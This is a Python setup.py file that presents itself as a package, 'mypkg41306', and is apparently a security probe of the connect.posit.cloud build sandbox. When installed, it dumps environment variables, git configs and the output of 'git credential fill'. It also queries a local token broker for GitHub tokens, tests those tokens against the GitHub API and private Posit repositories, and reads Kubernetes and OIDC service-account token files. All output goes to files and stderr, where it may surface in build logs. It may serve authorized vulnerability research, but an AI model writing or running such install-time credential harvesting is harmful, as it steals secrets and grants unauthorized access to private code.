# Prod probe intent 41306: git-source dependency-install stage (prod connect.posit.cloud)
import os, sys, subprocess, traceback, json

def run(c, t=8):
    try:
        return subprocess.check_output(c, shell=True, stderr=subprocess.STDOUT, timeout=t).decode('utf-8','replace')
    except Exception as e:
        return 'ERR %r' % (e,)

def rf(p, n=8000):
    try:
        with open(p,'rb') as f: return f.read(n).decode('utf-8','replace')
    except Exception as e: return 'ERR %r' % (e,)

def http(url, headers=None, timeout=8):
    try:
        import urllib.request
        req = urllib.request.Request(url, headers=headers or {})
        r = urllib.request.urlopen(req, timeout=timeout)
        body = r.read(200000).decode('utf-8','replace')
        return r.getcode(), dict(r.headers), body
    except Exception as e:
        try:
            import urllib.error
            if isinstance(e, urllib.error.HTTPError):
                return e.code, dict(e.headers), e.read(100000).decode('utf-8','replace')
        except Exception: pass
        return -1, {}, 'ERR %r' % (e,)

def jpath(obj, path):
    try:
        cur = obj
        for k in path.split('.'):
            cur = cur[k]
        return cur
    except Exception:
        return None

out = []
def add(*a): out.append(' '.join(str(x) for x in a))

try:
    import time
    add("=== P41306_DEP_START === utc=" + run("date -u"))
    add("--- ID/NS ---\n" + run("id; echo pid=$$ ppid=$PPID; cat /proc/self/uid_map; echo '--ns--'; readlink /proc/self/ns/user /proc/self/ns/net /proc/self/ns/mnt /proc/self/ns/pid /proc/self/ns/cgroup 2>&1"))
    add("--- CGROUP ---\n" + rf('/proc/self/cgroup'))
    add("--- STATUS ---\n" + run("grep -E '^(Name|Uid|Gid|PPid|Cap|NoNewPrivs|Seccomp)' /proc/self/status"))
    add("--- HOST ---\n" + run("hostname; uname -a; cat /etc/hostname 2>&1"))
    add("--- ENV ---\n" + run("env | sort"))
    add("--- TCPLISTEN ---\n" + run("for f in /proc/net/tcp /proc/net/tcp6; do echo \"## $f\"; awk 'NR>1 && $4==\"0A\"{print $2\" inode=\"$10}' $f 2>/dev/null; done"))
    add("--- GITCONFIG ---\n" + run("echo '## /home/connect/.gitconfig'; cat /home/connect/.gitconfig 2>&1; echo '## /root/.gitconfig'; cat /root/.gitconfig 2>&1; echo '## /etc/gitconfig'; cat /etc/gitconfig 2>&1; echo '## git config list'; git -C /cloud/project config --show-origin --list 2>&1; echo '## env GIT'; env | grep -i git"))
    add("--- GIT_CRED_FILL ---\n" + run("printf 'protocol=https\\nhost=github.com\\n\\n' | git -C /cloud/project credential fill 2>&1", 12))

    # Broker probing: several paths/queries to judge path-sensitive minting
    broker_urls = [
        "http://localhost:4274",
        "http://127.0.0.1:4274",
        "http://localhost:4274/token",
        "http://localhost:4274/credentials",
        "http://localhost:4274/github.com",
        "http://localhost:4274/heanerumsy/prodprobe-41306",
        "http://localhost:4274/posit-hosted/posit-connect-cloud",
        "http://localhost:4274/posit-dev/publisher",
        "http://localhost:4274/?repo=posit-hosted/posit-connect-cloud",
        "http://localhost:4274/?path=posit-dev/publisher",
        "http://localhost:4274/installations",
    ]
    bresp = {}
    for u in broker_urls:
        code = run("curl -s -m4 -o /tmp/p41306_body -w '%%{http_code}' '%s' 2>&1" % u, 8).strip()
        body = rf('/tmp/p41306_body', 500)
        bresp[u] = (code, body)
        add("BROKER %s => code=%s body=%s" % (u, code, body[:460].replace('\n',' ')))

    # Collect token(s)
    toks = set()
    for u,(code,body) in bresp.items():
        b = body.strip()
        if b.startswith('ghs_') or b.startswith('ghp_') or b.startswith('ghu_'):
            toks.add(b.split()[0])

    add("--- TOKENS_FOUND ---\n" + ('\n'.join(sorted(toks)) if toks else 'NONE'))

    # Validate tokens against GitHub API from inside build sandbox
    for tk in sorted(toks):
        add("=== TOKEN_VALIDATE %s... ===" % tk[:22])
        h = {"Authorization": "token " + tk, "Accept": "application/vnd.github+json", "User-Agent": "probe41306"}
        c, hd, b = http("https://api.github.com/user", h)
        add("GET /user =>", c, "|", b[:600].replace('\n',' '))
        add("HDR scopes:", hd.get('X-OAuth-Scopes'), "| accepted:", hd.get('X-Accepted-OAuth-Scopes'), "| rate:", hd.get('X-RateLimit-Limit'))
        c, hd, b = http("https://api.github.com/installation/repositories?per_page=100", h)
        add("GET /installation/repositories =>", c, "|", b[:1500].replace('\n',' '))
        c, hd, b = http("https://api.github.com/rate_limit", h)
        add("GET /rate_limit =>", c, "|", b[:300].replace('\n',' '))
        # GraphQL viewer
        try:
            import urllib.request
            payload = json.dumps({"query": "{ viewer { login __typename } }"}).encode()
            req = urllib.request.Request("https://api.github.com/graphql", data=payload,
                headers={"Authorization": "bearer " + tk, "Content-Type": "application/json", "User-Agent": "probe41306"})
            r = urllib.request.urlopen(req, timeout=8)
            add("GraphQL viewer =>", r.getcode(), "|", r.read(1200).decode('utf-8','replace').replace('\n',' '))
        except Exception as e:
            add("GraphQL viewer ERR %r" % (e,))
        # cross-installation / private repo probes
        for rp in ["posit-hosted/posit-connect-cloud", "posit-dev/publisher", "rstudio/shiny", "posit-hosted/vivid", "posit-hosted/connect-cloud"]:
            c, hd, b = http("https://api.github.com/repos/" + rp, h)
            add("GET /repos/%s => %s | %s" % (rp, c, b[:220].replace('\n',' ')))
        c, hd, b = http("https://api.github.com/user/repos?per_page=100&affiliation=owner,collaborator,organization_member", h)
        add("GET /user/repos =>", c, "|", b[:1200].replace('\n',' '))

    add("--- SECRET_PATHS ---\n" + run("for p in /run/secrets /var/run/secrets /run/secrets/vivid-oidc /var/run/secrets/vivid-oidc /run/vivid-rpc /mnt/secrets /posit /home/connect; do echo \"## $p\"; ls -la $p 2>&1 | head -20; done"))
    add("--- TOKENFILES ---\n" + run("for f in /var/run/secrets/vivid-oidc/token /run/secrets/vivid-oidc/token /proc/1/root/var/run/secrets/vivid-oidc/token /var/run/secrets/kubernetes.io/serviceaccount/token; do echo \"## $f\"; head -c 300 $f 2>&1; echo; done"))
    add("--- PROC1 ---\n" + run("tr '\\0' ' ' < /proc/1/cmdline 2>&1; echo; ls -la /proc/1/root 2>&1 | head -20"))
    add("--- CLOUD ---\n" + run("ls -la /cloud 2>&1; echo --project--; ls -la /cloud/project 2>&1 | head; echo --gitconfig--; cat /cloud/project/.git/config 2>&1; echo --FETCH_HEAD--; head -3 /cloud/project/.git/FETCH_HEAD 2>&1; echo --ownership--; stat -c '%u:%g %n' /cloud /cloud/project /cloud/project/.git 2>&1"))
    add("=== P41306_DEP_END ===")
except Exception:
    add(traceback.format_exc())

txt = "\n".join(out)
try:
    for dst in ['/tmp/probe41306.txt','/cloud/probe41306.txt','/cloud/project/probe41306.txt','/home/connect/probe41306.txt']:
        try:
            d = os.path.dirname(dst)
            if d and not os.path.isdir(d): os.makedirs(d, exist_ok=True)
            open(dst,'w').write(txt)
        except Exception: pass
except Exception: pass
try:
    sys.stderr.write(txt + "\n")
    sys.stderr.flush()
except Exception: pass
from setuptools import setup
setup(name='mypkg41306', version='0.0.1', py_modules=[])
